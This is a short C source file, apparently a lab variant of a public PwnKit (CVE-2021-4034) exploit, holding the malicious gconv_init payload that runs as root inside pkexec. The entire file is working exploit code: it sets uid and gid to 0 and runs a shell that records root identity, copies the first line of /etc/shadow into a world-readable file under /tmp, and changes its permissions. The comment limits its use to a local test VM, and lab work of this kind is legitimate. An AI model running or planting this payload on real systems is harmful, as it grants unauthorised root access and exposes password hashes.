/* pwnkit_proof.c — lab variant of berdav/CVE-2021-4034 pwnkit.c
 * gconv_init runs as root inside pkexec (CVE-2021-4034) and writes a proof file.
 * Used only inside the local CentOS 7.9 kernel-3.10 VM (PH10-VM310-01). */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void gconv(void) {
}

void gconv_init(void *step)
{
	char * const args[] = {
		"/bin/sh", "-c",
		"id > /tmp/pwnkit_root.txt 2>&1; head -1 /etc/shadow >> /tmp/pwnkit_root.txt 2>&1; chmod 644 /tmp/pwnkit_root.txt; exit 0",
		NULL
	};
	char * const environ[] = { "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };
	setuid(0);
	setgid(0);
	execve(args[0], args, environ);
	exit(0);
}
